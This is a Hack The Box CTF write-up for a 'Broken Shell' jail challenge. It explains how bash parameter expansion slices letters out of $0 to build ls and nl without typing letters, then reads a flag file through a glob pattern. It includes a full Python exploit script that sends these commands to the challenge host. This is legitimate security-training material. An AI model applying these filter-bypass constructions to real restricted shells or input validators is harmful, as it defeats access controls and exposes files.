---
type: challenge
platform: Hack The Box
category: "misc"
difficulty: "medium"
status: Documents
date_started: 2026-02-02
date_completed: 2026-02-02
tags:
  - htb
  - challenge
---

# Broken Shell

## Overview

> [!note] Challenge Scenario
> A "secure sandbox environment" that only allows specific symbols and numbers. The challenge presents a restricted bash shell where only certain characters are permitted.
>
> **Allowed characters:**
>
> ```
> ^[0-9${}/?"[:space:]:&>_=()]+$
> ```
>
> This means:
>
> - Numbers 0-9
> - `$`, `{`, `}`, `/`, `?`, `"`, spaces, `:`, `&`, `>`, `_`, `=`, `(`, `)`
> - **NO letters allowed!**

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

The key insight is that bash's parameter expansion `${var:offset:length}` allows extracting individual characters from variables without using letters directly.

The `$0` variable contained the script path: `/home/restricted_user/broken_shell.sh`

This gave us access to letters at specific positions:
| Position | Character |
|----------|-----------|
| 1 | h |
| 2 | o |
| 3 | m |
| 4 | e |
| 6 | r |
| 8 | s |
| 9 | t |
| 11 | i |
| 12 | c |
| 15 | d |
| 16 | \_ |
| 17 | u |
| 22 | b |
| 25 | k |
| 27 | n |
| 32 | l |

## Exploitation

### Step 1: List files with `ls`

Construct `ls` using parameter expansion:

```bash
${0:32:1}${0:8:1}
# l(32) + s(8) = "ls"
```

Output revealed: `this_is_the_flag_gg`

### Step 2: Read file with `nl` (number lines)

```bash
${0:27:1}${0:32:1} ???????????????????
# n(27) + l(32) = "nl"
# ??????????????????? = glob pattern matching 19-character filename
```

Output:

```
     1	'This file contains the flag. The problem is that it is not on the first line so you have to read the whole file to get it :) '
     2	'
     3	HTB{REDACTED}
```

### Alternative Commands

Other commands that could be constructed from available characters:

- **source**: `${0:8:1}${0:2:1}${0:17:1}${0:6:1}${0:12:1}${0:4:1}` (s+o+u+r+c+e)
- **sort**: `${0:8:1}${0:2:1}${0:6:1}${0:9:1}` (s+o+r+t)
- **more**: `${0:3:1}${0:2:1}${0:6:1}${0:4:1}` (m+o+r+e)

### Full Exploit Script

```python
#!/usr/bin/env python3
"""
Broken Shell - HackTheBox Jail Escape
Uses bash parameter expansion to construct commands without letters
"""
import socket

HOST = "94.237.120.233"
PORT = 33556

def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    return s

def send_cmd(s, cmd):
    s.send((cmd + "\n").encode())
    return s.recv(4096).decode()

# $0 = /home/restricted_user/broken_shell.sh
# Positions: h(1) o(2) m(3) e(4) r(6) s(8) t(9) i(11) c(12) d(15) _(16) u(17) b(22) k(25) n(27) l(32)

# Construct "ls"
ls_cmd = '${0:32:1}${0:8:1}'  # l + s

# Construct "nl" (number lines - reads whole file)
nl_cmd = '${0:27:1}${0:32:1}'  # n + l

# Glob pattern for 19-character filename "this_is_the_flag_gg"
filename = '?' * 19

s = connect()
print(s.recv(4096).decode())  # Banner

# List files
print(f"[*] Sending: {ls_cmd}")
print(send_cmd(s, ls_cmd))

# Read flag file
cmd = f'{nl_cmd} {filename}'
print(f"[*] Sending: {cmd}")
print(send_cmd(s, cmd))

s.close()
```

> [!info] Tools Used
>
> - `python3`
> - `netcat`

## Flag

`HTB{...}`

## 📚 References

- [Bash Parameter Expansion](https://www.gnu.org/software/bash/manual/html_node/Shell-Parameter-Expansion.html)
- [Bash Jail Escape Techniques](https://book.hacktricks.xyz/linux-hardening/bypass-bash-restrictions)
